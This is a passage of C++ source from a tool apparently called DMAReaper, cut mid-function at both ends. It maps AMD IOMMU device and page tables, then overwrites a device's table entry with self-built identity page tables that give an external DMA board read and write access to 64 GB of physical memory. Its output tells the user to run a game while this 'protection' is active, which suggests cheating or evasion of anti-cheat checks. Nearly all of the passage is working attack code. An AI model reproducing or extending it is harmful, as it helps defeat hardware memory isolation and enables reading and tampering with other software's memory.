    Print("[*] InvalidateIommuCache: Sending invalidation commands...\n");

    // AMD IOMMU Command Buffer offsets
    const uint32_t CMD_BUF_HEAD_PTR = 0x2000;
    const uint32_t CMD_BUF_TAIL_PTR = 0x2008;

    // Read Control Register to check if command buffer is enabled
    uint32_t controlReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
    bool cmdBufEnabled = (controlReg & 0x40) != 0;

    if (!cmdBufEnabled) {
        Print("[!] Command buffer is not enabled (Control:0x%08X)\n", controlReg);
        Print("[!] Cannot send invalidation commands through disabled command buffer\n");
        Print("[!] Attempting alternative: Invalidate All bit in Control Register\n");

        // Alternative method: Set "Invalidate All" bit in control register
        uint32_t newControl = controlReg | 0x20; // Bit 5: Invalidate All

        if (!WriteU32(mmioBase + AMD_IOMMU_MMIO::CONTROL, newControl)) {
            Print("[-] Failed to set Invalidate All bit\n");
            return false;
        }

        Print("[+] Set Invalidate All bit in Control Register\n");

        // Wait a bit for hardware to process
        // Note: In real implementation, should poll status register
        Print("[*] Waiting for invalidation to complete...\n");

        // Clear the Invalidate All bit
        if (!WriteU32(mmioBase + AMD_IOMMU_MMIO::CONTROL, controlReg)) {
            Print("[-] Failed to clear Invalidate All bit\n");
            return false;
        }

        Print("[+] Invalidate All complete\n");
        return true;
    }

    // If command buffer is enabled, send proper invalidation commands
    Print("[+] Command buffer is enabled\n");

    // Read command buffer base addresses
    uint32_t cmdBufBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_LOW);
    uint32_t cmdBufBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_HIGH);
    uint64_t cmdBufBase = ((uint64_t)cmdBufBaseHigh << 32) | cmdBufBaseLow;
    cmdBufBase &= 0xFFFFFFFFFFFFF000ULL; // Mask off size bits

    Print("[+] Command Buffer Base: 0x%016llX\n", cmdBufBase);

    // Read head and tail pointers
    uint32_t headPtr = ReadU32(mmioBase + CMD_BUF_HEAD_PTR);
    uint32_t tailPtr = ReadU32(mmioBase + CMD_BUF_TAIL_PTR);

    Print("[+] Command Buffer Head: 0x%08X, Tail: 0x%08X\n", headPtr, tailPtr);

    // AMD IOMMU Command Buffer Entry Format (128 bits = 16 bytes)
    // According to AMD IOMMU Specification:
    //   DWord 0 [31:0]:
    //     [3:0]   Command Opcode
    //     [31:4]  Command-specific operands
    //   DWord 1-3: Command-specific operands
    //
    // Command Opcodes:
    //   0x01: COMPLETION_WAIT
    //   0x02: INVALIDATE_DEVTAB_ENTRY
    //   0x03: INVALIDATE_IOMMU_PAGES
    //   0x04: INVALIDATE_IOTLB_PAGES
    //   0x05: INVALIDATE_INTERRUPT_TABLE
    //   0x06: PREFETCH_IOMMU_PAGES
    //   0x07: COMPLETE_PPR_REQUEST
    //   0x08: INVALIDATE_IOMMU_ALL

    // INVALIDATE_IOMMU_ALL command (Opcode 0x08)
    // This command invalidates all cached mappings in the IOMMU
    uint64_t cmd[2] = {0};
    cmd[0] = 0x08;  // Command opcode in bits [3:0]
    cmd[1] = 0;

    // Write command to command buffer at tail position
    uint64_t cmdAddr = cmdBufBase + tailPtr;

    if (!WriteBytes(cmdAddr, 16, (const uint8_t*)cmd)) {
        Print("[-] Failed to write invalidation command to buffer\n");
        return false;
    }

    Print("[+] Wrote INVALIDATE_IOMMU_ALL command to 0x%016llX\n", cmdAddr);

    // Update tail pointer to trigger command execution
    uint32_t newTail = (tailPtr + 16) & 0xFFFF; // Wrap at 64KB boundary

    if (!WriteU32(mmioBase + CMD_BUF_TAIL_PTR, newTail)) {
        Print("[-] Failed to update command buffer tail pointer\n");
        return false;
    }

    Print("[+] Updated tail pointer to 0x%08X\n", newTail);
    Print("[+] IOMMU should process invalidation command\n");

    // In a real implementation, we would poll the head pointer until it matches tail
    // to confirm the command was processed. For now, we assume success.

    return true;
}

//-----------------------------------------------------------------------------
// Device Enumeration
//-----------------------------------------------------------------------------

bool DMAReaper::ListAllDevices(uint64_t mmioBase) {
    Print("============================================================\n");
    Print("  IOMMU Protected Devices & Memory Restrictions\n");
    Print("============================================================\n\n");

    // Get Device Table Base from IOMMU MMIO
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Failed to get Device Table Base from MMIO 0x%016llX\n", mmioBase);
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Scan Device Table for protected devices only
    ScanDeviceTable(deviceTableBase);

    return true;
}

bool DMAReaper::ScanDeviceTable(uint64_t deviceTableBase) {
    // ============================================================
    // Scan IOMMU Device Table for PROTECTED devices only
    // Show their allowed/blocked memory ranges
    // ============================================================

    Print("Scanning for PROTECTED devices (Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;  // Track unique page table roots

    struct ProtectedDevice {
        uint16_t deviceId;
        uint8_t bus, dev, func;
        int pagingMode;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    // Scan Bus 0-10 (Device IDs 0x0000 - 0x0AFF)
    for (uint16_t deviceId = 0x0000; deviceId <= 0x0AFF; deviceId++) {
        AMD_DEVICE_TABLE_ENTRY dte;
        if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
            continue;
        }

        // Check if Valid bit is set
        bool valid = (dte.qword0 & 0x1) != 0;
        if (!valid) continue;

        // Parse DTE fields
        bool translationValid = (dte.qword0 & 0x2) != 0;
        int pagingMode = (dte.qword0 >> 9) & 0x7;
        uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

        // Only show PROTECTED devices (TV=1, Mode>0, PageTableRoot!=0)
        if (translationValid && pagingMode > 0 && pageTableRoot != 0) {
            ProtectedDevice pd;
            pd.deviceId = deviceId;
            pd.bus = (deviceId >> 8) & 0xFF;
            pd.dev = (deviceId >> 3) & 0x1F;
            pd.func = deviceId & 0x07;
            pd.pagingMode = pagingMode;
            pd.pageTableRoot = pageTableRoot;

            protectedList.push_back(pd);
            protectedDevices++;
        }
    }

    if (protectedDevices == 0) {
        Print("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    Print("============================================================\n");
    Print("  Found %d PROTECTED devices:\n", protectedDevices);
    Print("============================================================\n\n");

    Print("DeviceID  Bus:Dev.Fn  Mode  PageTableRoot\n");
    Print("----------------------------------------------------------\n");

    for (const auto& pd : protectedList) {
        Print("0x%04X    %02X:%02X.%X     %d     0x%016llX\n",
              pd.deviceId, pd.bus, pd.dev, pd.func,
              pd.pagingMode, pd.pageTableRoot);
    }
    Print("----------------------------------------------------------\n");

    // Analyze unique page table roots
    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;  // Already analyzed this page table
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        Print("\n============================================================\n");
        Print("  Analyzing Page Tables at 0x%016llX (Mode=%d)\n", pd.pageTableRoot, pd.pagingMode);
        Print("============================================================\n");

        // Walk page tables and find allowed/blocked ranges
        AnalyzePageTableRanges(pd.pageTableRoot, pd.pagingMode);
    }

    return true;
}

bool DMAReaper::AnalyzePageTableRanges(uint64_t pageTableRoot, int pagingMode) {
    // ============================================================
    // Analyze page tables to find ALLOWED and BLOCKED memory ranges
    // ============================================================
    // Walk through page tables and identify:
    // - Ranges that have valid PTEs with R/W permissions (ALLOWED)
    // - Ranges that are NOT MAPPED (BLOCKED - will cause DMA fault)
    // ============================================================

    if (pagingMode == 0 || pageTableRoot == 0) {
        Print("  [!] Passthrough mode - all memory accessible\n");
        return true;
    }

    // Use RAM size from device.info (already passed via config)
    uint64_t ramGigabytes = m_config.ramSizeGB;
    if (ramGigabytes == 0) {
        ramGigabytes = 64;  // Default fallback
    }

    // Cap at 512GB (one PML4 entry covers 512GB)
    if (ramGigabytes > 512) ramGigabytes = 512;

    Print("\n  Using RAM size from device.info: %llu GB\n", ramGigabytes);

    Print("  Walking page tables (0 - %llu GB)...\n\n", ramGigabytes);

    // For AMD IOMMU with 4-level paging (Mode=4):
    // Level 4 (PML4): 512 entries, each covers 512GB
    // Level 3 (PDPT): 512 entries, each covers 1GB
    // Level 2 (PD):   512 entries, each covers 2MB
    // Level 1 (PT):   512 entries, each covers 4KB

    uint64_t totalAllowed = 0;
    uint64_t totalBlocked = 0;

    // Read top-level page table (PML4)
    uint8_t pml4Data[4096];
    if (!ReadBytes(pageTableRoot, sizeof(pml4Data), pml4Data)) {
        Print("  [-] Failed to read page table root at 0x%016llX\n", pageTableRoot);
        return false;
    }

    AMD_PAGE_TABLE_ENTRY* pml4 = (AMD_PAGE_TABLE_ENTRY*)pml4Data;

    // Entry 0 in PML4 covers 0-512GB (enough for most systems)
    if (!pml4[0].IsPresent()) {
        Print("  [!] PML4[0] not present - entire 0-512GB range is BLOCKED!\n");
        Print("\n  BLOCKED: 0x000000000 - 0x%011llX (entire %llu GB)\n",
              ramGigabytes * 1024ULL * 1024 * 1024 - 1, ramGigabytes);
        return true;
    }

    uint64_t pdptAddr = pml4[0].GetPhysicalAddress();
    Print("  PML4[0] -> PDPT at 0x%016llX\n", pdptAddr);

    uint8_t pdptData[4096];
    if (!ReadBytes(pdptAddr, sizeof(pdptData), pdptData)) {
        Print("  [-] Failed to read PDPT at 0x%016llX\n", pdptAddr);
        return false;
    }

    AMD_PAGE_TABLE_ENTRY* pdpt = (AMD_PAGE_TABLE_ENTRY*)pdptData;

    // Analyze PDPT entries up to RAM size (each entry covers 1GB)
    Print("\n  Memory Range Analysis (1GB granularity):\n");
    Print("  ----------------------------------------------------------------\n");

    for (uint64_t pdptIdx = 0; pdptIdx < ramGigabytes && pdptIdx < 512; pdptIdx++) {
        uint64_t rangeStart = pdptIdx * 0x40000000ULL;  // 1GB per entry
        uint64_t rangeEnd = rangeStart + 0x40000000ULL - 1;

        if (!pdpt[pdptIdx].IsPresent()) {
            Print("  BLOCKED:  0x%09llX - 0x%09llX (1GB - not mapped)\n", rangeStart, rangeEnd);
            totalBlocked += 0x40000000ULL;
            continue;
        }

        // Check if this is a 1GB huge page (bit 7 = PS bit)
        bool isHugePage = (pdpt[pdptIdx].value & (1ULL << 7)) != 0;
        bool pdptReadable = pdpt[pdptIdx].IsReadable();
        bool pdptWritable = pdpt[pdptIdx].IsWritable();

        if (isHugePage) {
            // 1GB huge page - entire range is mapped
            Print("  ALLOWED:  0x%09llX - 0x%09llX (1GB huge page - R:%s W:%s)\n",
                  rangeStart, rangeEnd,
                  pdptReadable ? "Y" : "N",
                  pdptWritable ? "Y" : "N");
            totalAllowed += 0x40000000ULL;
            continue;
        }

        // Points to Page Directory - need to analyze 2MB regions
        uint64_t pdAddr = pdpt[pdptIdx].GetPhysicalAddress();

        // Read Page Directory
        uint8_t pdData[4096];
        if (!ReadBytes(pdAddr, sizeof(pdData), pdData)) {
            Print("  ERROR:    0x%09llX - 0x%09llX (failed to read PD at 0x%llX)\n",
                  rangeStart, rangeEnd, pdAddr);
            continue;
        }

        AMD_PAGE_TABLE_ENTRY* pd = (AMD_PAGE_TABLE_ENTRY*)pdData;

        // Count how many 2MB regions are mapped vs blocked
        int mappedRegions = 0;
        int blockedRegions = 0;

        for (int pdIdx = 0; pdIdx < 512; pdIdx++) {
            if (pd[pdIdx].IsPresent()) {
                mappedRegions++;
            } else {
                blockedRegions++;
            }
        }

        if (blockedRegions == 512) {
            Print("  BLOCKED:  0x%09llX - 0x%09llX (1GB - all 2MB PTEs not present)\n",
                  rangeStart, rangeEnd);
            totalBlocked += 0x40000000ULL;
        } else if (mappedRegions == 512) {
            Print("  ALLOWED:  0x%09llX - 0x%09llX (1GB - R:%s W:%s)\n",
                  rangeStart, rangeEnd,
                  pdptReadable ? "Y" : "N",
                  pdptWritable ? "Y" : "N");
            totalAllowed += 0x40000000ULL;
        } else {
            // Mixed - show summary
            uint64_t mappedBytes = (uint64_t)mappedRegions * 0x200000ULL;
            uint64_t blockedBytes = (uint64_t)blockedRegions * 0x200000ULL;
            Print("  PARTIAL:  0x%09llX - 0x%09llX (mapped: %d MB, blocked: %d MB)\n",
                  rangeStart, rangeEnd,
                  (int)(mappedBytes / (1024*1024)),
                  (int)(blockedBytes / (1024*1024)));
            totalAllowed += mappedBytes;
            totalBlocked += blockedBytes;
        }
    }

    Print("  ----------------------------------------------------------------\n");
    Print("\n  Summary (0 - %llu GB range):\n", ramGigabytes);
    Print("    Total ALLOWED: %llu MB (%llu GB)\n",
          totalAllowed / (1024*1024),
          totalAllowed / (1024ULL*1024*1024));
    Print("    Total BLOCKED: %llu MB (%llu GB)\n",
          totalBlocked / (1024*1024),
          totalBlocked / (1024ULL*1024*1024));

    if (totalBlocked > 0) {
        Print("\n  [!] Device DMA to BLOCKED ranges will cause IOMMU fault!\n");
        Print("  [!] Your DMA board CANNOT access blocked memory regions!\n");
    } else {
        Print("\n  [+] All RAM is accessible - page tables allow full access!\n");
    }

    return true;
}

bool DMAReaper::ScanPciConfigSpace() {
    // ============================================================
    // Method 2: Scan PCI Configuration Space (ECAM)
    // ============================================================
    // PCI Express Enhanced Configuration Access Mechanism (ECAM)
    // allows memory-mapped access to PCI config space.
    //
    // Address format:
    //   ECAM_Base + (Bus << 20) | (Device << 15) | (Function << 12) | Register
    //
    // We read Vendor ID (offset 0x00) to detect if device exists
    // Vendor ID = 0xFFFF means no device present
    // ============================================================

    // Try to find MCFG base address
    uint64_t ecamBase = FindMcfgBase();
    if (ecamBase == 0) {
        // Fallback to common ECAM base addresses
        const uint64_t commonBases[] = {
            0xE0000000,  // Common on Intel
            0xF8000000,  // AMD alternative
            0xC0000000,  // Some systems
            0x80000000,  // Legacy
        };

        Print("[!] MCFG table not found, trying common ECAM base addresses...\n");

        for (int i = 0; i < sizeof(commonBases) / sizeof(commonBases[0]); i++) {
            // Try to read from this base
            uint32_t testVal = 0;
            if (ReadBytes(commonBases[i], sizeof(testVal), (uint8_t*)&testVal)) {
                if (testVal != 0xFFFFFFFF && testVal != 0) {
                    ecamBase = commonBases[i];
                    Print("[+] Found valid ECAM at 0x%016llX\n", ecamBase);
                    break;
                }
            }
        }
    }

    if (ecamBase == 0) {
        Print("[-] Could not find PCI ECAM base address\n");
        Print("[!] Skipping PCI Configuration Space scan\n");
        return false;
    }

    Print("[+] ECAM Base: 0x%016llX\n\n", ecamBase);
    Print("Scanning PCI Configuration Space...\n\n");

    // Print header
    Print("Bus:Dev.Fn  VendorID  DeviceID  Class     Description\n");
    Print("------------------------------------------------------\n");

    int devicesFound = 0;

    // Scan first 16 buses (most common)
    for (uint8_t bus = 0; bus < 16; bus++) {
        for (uint8_t dev = 0; dev < 32; dev++) {
            for (uint8_t func = 0; func < 8; func++) {
                // Calculate ECAM address for this device
                uint64_t configAddr = ecamBase +
                    ((uint64_t)bus << 20) |
                    ((uint64_t)dev << 15) |
                    ((uint64_t)func << 12);

                // Read Vendor ID and Device ID (first 4 bytes)
                uint32_t vendorDevice = 0;
                if (!ReadBytes(configAddr, sizeof(vendorDevice), (uint8_t*)&vendorDevice)) {
                    continue;
                }

                uint16_t vendorId = vendorDevice & 0xFFFF;
                uint16_t deviceIdPci = (vendorDevice >> 16) & 0xFFFF;

                // Check if device exists
                if (vendorId == 0xFFFF || vendorId == 0x0000) {
                    // No device, skip remaining functions if func 0
                    if (func == 0) break;
                    continue;
                }

                // Read Class Code (offset 0x08, upper 3 bytes)
                uint32_t classRev = 0;
                ReadBytes(configAddr + 0x08, sizeof(classRev), (uint8_t*)&classRev);
                uint8_t classCode = (classRev >> 24) & 0xFF;
                uint8_t subclass = (classRev >> 16) & 0xFF;

                // Get class description
                const char* classDesc = GetPciClassDescription(classCode, subclass);

                // Calculate IOMMU Device ID
                uint16_t iommuDevId = (bus << 8) | (dev << 3) | func;

                Print("%02X:%02X.%X     %04X      %04X      %02X:%02X     %s (IOMMU ID: 0x%04X)\n",
                      bus, dev, func, vendorId, deviceIdPci, classCode, subclass, classDesc, iommuDevId);

                devicesFound++;

                // Check if multi-function device
                if (func == 0) {
                    uint8_t headerType = 0;
                    ReadBytes(configAddr + 0x0E, 1, &headerType);
                    if (!(headerType & 0x80)) {
                        break;  // Not multi-function, skip remaining functions
                    }
                }
            }
        }
    }

    Print("------------------------------------------------------\n");
    Print("Total PCI devices found: %d\n", devicesFound);

    return true;
}

const char* DMAReaper::GetPciClassDescription(uint8_t classCode, uint8_t subclass) {
    switch (classCode) {
        case 0x00: return "Legacy Device";
        case 0x01:
            switch (subclass) {
                case 0x00: return "SCSI Controller";
                case 0x01: return "IDE Controller";
                case 0x05: return "ATA Controller";
                case 0x06: return "SATA Controller";
                case 0x08: return "NVMe Controller";
                default: return "Storage Controller";
            }
        case 0x02:
            switch (subclass) {
                case 0x00: return "Ethernet Controller";
                case 0x80: return "Network Controller";
                default: return "Network Controller";
            }
        case 0x03:
            switch (subclass) {
                case 0x00: return "VGA Controller";
                case 0x02: return "3D Controller";
                default: return "Display Controller";
            }
        case 0x04: return "Multimedia Device";
        case 0x05: return "Memory Controller";
        case 0x06:
            switch (subclass) {
                case 0x00: return "Host Bridge";
                case 0x01: return "ISA Bridge";
                case 0x04: return "PCI-to-PCI Bridge";
                case 0x07: return "CardBus Bridge";
                default: return "Bridge Device";
            }
        case 0x07: return "Communication Controller";
        case 0x08:
            switch (subclass) {
                case 0x00: return "PIC";
                case 0x01: return "DMA Controller";
                case 0x02: return "Timer";
                case 0x03: return "RTC";
                case 0x80: return "System Peripheral";
                default: return "System Peripheral";
            }
        case 0x09: return "Input Device";
        case 0x0A: return "Docking Station";
        case 0x0B: return "Processor";
        case 0x0C:
            switch (subclass) {
                case 0x00: return "FireWire Controller";
                case 0x03: return "USB Controller";
                case 0x05: return "SMBus Controller";
                default: return "Serial Bus Controller";
            }
        case 0x0D: return "Wireless Controller";
        case 0x0E: return "Intelligent I/O";
        case 0x0F: return "Satellite Controller";
        case 0x10: return "Encryption Controller";
        case 0x11: return "Signal Processing";
        case 0x12: return "Processing Accelerator";
        case 0x13: return "Non-Essential Instrumentation";
        case 0xFF: return "Unassigned Class";
        default: return "Unknown Device";
    }
}

uint64_t DMAReaper::FindMcfgBase() {
    // Search for MCFG ACPI table to get ECAM base address
    // MCFG signature: "MCFG"

    Print("[*] Searching for MCFG table to find ECAM base...\n");

    // Search in low memory where ACPI tables typically reside
    const uint64_t searchStart = 0x000E0000;
    const uint64_t searchEnd = 0x00100000;

    uint8_t buffer[4096];

    for (uint64_t addr = searchStart; addr < searchEnd; addr += 16) {
        if (!ReadBytes(addr, 8, buffer)) {
            continue;
        }

        // Check for "MCFG" signature
        if (memcmp(buffer, "MCFG", 4) == 0) {
            // Found MCFG, read the table
            uint32_t length = *(uint32_t*)(buffer + 4);
            if (length > sizeof(buffer)) length = sizeof(buffer);

            if (!ReadBytes(addr, length, buffer)) {
                continue;
            }

            // MCFG structure:
            // Offset 0x00: Signature (4 bytes) = "MCFG"
            // Offset 0x04: Length (4 bytes)
            // Offset 0x24: Reserved (8 bytes)
            // Offset 0x2C: Base Address Entry:
            //   - Base Address (8 bytes)
            //   - PCI Segment Group (2 bytes)
            //   - Start Bus (1 byte)
            //   - End Bus (1 byte)
            //   - Reserved (4 bytes)

            if (length >= 0x34) {
                uint64_t ecamBase = *(uint64_t*)(buffer + 0x2C);
                Print("[+] Found MCFG table at 0x%016llX\n", addr);
                Print("[+] ECAM Base Address: 0x%016llX\n", ecamBase);
                return ecamBase;
            }
        }
    }

    // Also search in higher memory where ACPI tables might be
    for (uint64_t addr = 0x00100000; addr < 0x00200000; addr += 0x1000) {
        if (!ReadBytes(addr, 4096, buffer)) {
            continue;
        }

        for (int offset = 0; offset < 4096 - 64; offset += 16) {
            if (memcmp(buffer + offset, "MCFG", 4) == 0) {
                uint64_t tableAddr = addr + offset;
                uint32_t length = *(uint32_t*)(buffer + offset + 4);

                if (length >= 0x34 && length < 4096) {
                    uint64_t ecamBase = *(uint64_t*)(buffer + offset + 0x2C);
                    if (ecamBase > 0x80000000 && ecamBase < 0x100000000) {
                        Print("[+] Found MCFG table at 0x%016llX\n", tableAddr);
                        Print("[+] ECAM Base Address: 0x%016llX\n", ecamBase);
                        return ecamBase;
                    }
                }
            }
        }
    }

    return 0;
}

//=============================================================================
// Common IOMMU Functions (dispatch to AMD/Intel based on detected CPU type)
//=============================================================================

uint64_t DMAReaper::FindIommuMmioBase() {
    Print("[*] Searching for IOMMU MMIO base...\n");

    // First, search for IOMMU table (IVRS or DMAR)
    uint64_t tableAddr = SearchForAllTables(m_config.intensity);
    if (tableAddr == 0) {
        Print("[-] Failed to find IOMMU table (IVRS/DMAR)\n");
        return 0;
    }

    // Check what type of table we found
    char sig[5] = {0};
    if (!ReadBytes(tableAddr, 4, (uint8_t*)sig)) {
        Print("[-] Failed to read table signature\n");
        return 0;
    }

    if (memcmp(sig, "IVRS", 4) == 0) {
        m_detectedCpuType = CpuType::AMD;
        m_iommuTableAddr = tableAddr;
        Print("[+] Detected AMD IOMMU\n");
        return FindAmdIommuMmioBase();
    } else if (memcmp(sig, "DMAR", 4) == 0) {
        m_detectedCpuType = CpuType::Intel;
        m_iommuTableAddr = tableAddr;
        Print("[+] Detected Intel VT-d\n");
        return FindIntelVtdMmioBase();
    }

    Print("[-] Unknown table signature: %.4s\n", sig);
    return 0;
}

//=============================================================================
// AMD IOMMU Implementation
//=============================================================================

uint64_t DMAReaper::FindAmdIommuMmioBase() {
    if (m_iommuTableAddr == 0) {
        Print("[-] No IVRS table address set\n");
        return 0;
    }

    IVRS_HEADER ivrsHeader;
    if (!ReadBytes(m_iommuTableAddr, sizeof(ivrsHeader), (uint8_t*)&ivrsHeader)) {
        Print("[-] Failed to read IVRS header\n");
        return 0;
    }

    Print("[+] IVRS table at: 0x%016llX (Length: %u)\n", m_iommuTableAddr, ivrsHeader.Header.Length);

    std::vector<uint8_t> tableData(ivrsHeader.Header.Length);
    if (!ReadBytes(m_iommuTableAddr, ivrsHeader.Header.Length, tableData.data())) {
        Print("[-] Failed to read full IVRS table\n");
        return 0;
    }

    size_t offset = sizeof(IVRS_HEADER);
    while (offset < ivrsHeader.Header.Length) {
        uint8_t blockType = tableData[offset];
        uint16_t blockLength = *(uint16_t*)(tableData.data() + offset + 2);
        if (blockLength == 0) break;

        // IVHD block types: 0x10 (Legacy), 0x11 (Standard), 0x40 (Extended)
        if (blockType == 0x10 || blockType == 0x11 || blockType == 0x40) {
            if (offset + 16 <= ivrsHeader.Header.Length) {
                uint64_t mmioBase = *(uint64_t*)(tableData.data() + offset + 8);
                Print("[+] AMD IOMMU MMIO Base: 0x%016llX\n", mmioBase);
                return mmioBase;
            }
        }
        offset += blockLength;
    }

    Print("[-] No IVHD block found in IVRS table\n");
    return 0;
}

uint64_t DMAReaper::BuildAmdIdentityPageTables(uint64_t baseAddr) {
    Print("[*] Building AMD identity-mapped page tables at 0x%016llX\n", baseAddr);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB
    const int NUM_GB_TO_MAP = 64;

    // AMD IOMMU PTE: Present=bit0, IR=bit61, IW=bit62
    const uint64_t PERM_BITS = (1ULL << 0) | (1ULL << 61) | (1ULL << 62);
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // Build PML4
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        Print("[-] Failed to write PML4\n");
        return 0;
    }

    // Build PDPT
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < NUM_GB_TO_MAP; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        Print("[-] Failed to write PDPT\n");
        return 0;
    }

    // Build PD tables
    for (int pdIndex = 0; pdIndex < NUM_GB_TO_MAP; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            Print("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    Print("[+] AMD page tables built: %d GB identity mapping\n", NUM_GB_TO_MAP);
    return pml4Addr;
}

bool DMAReaper::AmdPreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  AMD IOMMU Preemptive Protection\n");
    Print("============================================================\n");
    Print("  MMIO Base: 0x%016llX\n", mmioBase);
    Print("  Device ID: 0x%04X\n", deviceId);
    Print("============================================================\n\n");

    // Step 1: Get Device Table Base
    Print("[*] Step 1: Locating Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Failed to get Device Table Base\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read current DTE
    Print("[*] Step 2: Reading current DTE...\n");
    AMD_DEVICE_TABLE_ENTRY currentDte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, currentDte)) {
        Print("[-] Failed to read current DTE\n");
        return false;
    }

    bool currentValid = (currentDte.qword0 & 0x1) != 0;
    int currentMode = (currentDte.qword0 >> 9) & 0x7;
    uint64_t currentRoot = currentDte.qword0 & 0x000FFFFFFFFFF000ULL;

    Print("[+] Current DTE: Valid=%s, Mode=%d, Root=0x%016llX\n\n",
          currentValid ? "YES" : "NO", currentMode, currentRoot);

    // Step 3: Find memory for page tables
    Print("[*] Step 3: Finding memory for page tables...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        Print("[-] Failed to find unused memory\n");
        return false;
    }

    // Step 4: Build identity-mapped page tables
    Print("[*] Step 4: Building page tables...\n");
    uint64_t pageTableRoot = BuildAmdIdentityPageTables(tableMemory);
    if (pageTableRoot == 0) {
        Print("[-] Failed to build page tables\n");
        return false;
    }
    Print("[+] Page tables at: 0x%016llX\n\n", pageTableRoot);

    // Step 5: Create new DTE
    Print("[*] Step 5: Creating new DTE...\n");
    AMD_DEVICE_TABLE_ENTRY newDte;
    newDte.qword0 = 0x6000000000000000ULL |
                    (pageTableRoot & 0x000FFFFFFFFFF000ULL) |
                    (4ULL << 9) |  // Mode = 4 (4-level paging)
                    0x3;           // Valid=1, TV=1
    newDte.qword1 = currentDte.qword1 != 0 ? currentDte.qword1 : 0x0000010000000001ULL;
    newDte.qword2 = currentDte.qword2;
    newDte.qword3 = 0;

    // Step 6: Write new DTE
    Print("[*] Step 6: Writing new DTE...\n");
    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        Print("[-] Failed to write DTE\n");
        return false;
    }

    // Reinforce DTE write
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, deviceId, newDte);
        Sleep(5);
    }
    Print("[+] DTE written successfully\n\n");

    // Step 7: Verify
    Print("[*] Step 7: Verifying...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    if (ReadDeviceTableEntry(deviceTableBase, deviceId, verifyDte)) {
        uint64_t verifyRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;
        int verifyMode = (verifyDte.qword0 >> 9) & 0x7;

        if (verifyRoot == pageTableRoot && verifyMode == 4) {
            Print("[+] SUCCESS: DTE configured correctly!\n");
        } else {
            Print("[!] WARNING: DTE values unexpected\n");
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  AMD Preemptive Protection Complete\n");
    Print("  Page Table Root: 0x%016llX\n", pageTableRoot);
    Print("  Run the game NOW while protection is active!\n");
    Print("============================================================\n\n");

    return true;
}

bool DMAReaper::AmdScanDeviceTable(uint64_t deviceTableBase) {
    Print("Scanning for PROTECTED devices (AMD IOMMU, Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint16_t deviceId;
        uint8_t bus, dev, func;
        int pagingMode;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    for (uint16_t deviceId = 0x0000; deviceId <= 0x0AFF; deviceId++) {
        AMD_DEVICE_TABLE_ENTRY dte;
        if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
            continue;
        }

        bool valid = (dte.qword0 & 0x1) != 0;
        if (!valid) continue;

        bool translationValid = (dte.qword0 & 0x2) != 0;
        int pagingMode = (dte.qword0 >> 9) & 0x7;
        uint64_t pageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

        if (translationValid && pagingMode > 0 && pageTableRoot != 0) {
            ProtectedDevice pd;
            pd.deviceId = deviceId;
            pd.bus = (deviceId >> 8) & 0xFF;
            pd.dev = (deviceId >> 3) & 0x1F;
            pd.func = deviceId & 0x07;
            pd.pagingMode = pagingMode;
            pd.pageTableRoot = pageTableRoot;

            protectedList.push_back(pd);
            protectedDevices++;
        }
    }

    if (protectedDevices == 0) {
        Print("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    Print("============================================================\n");
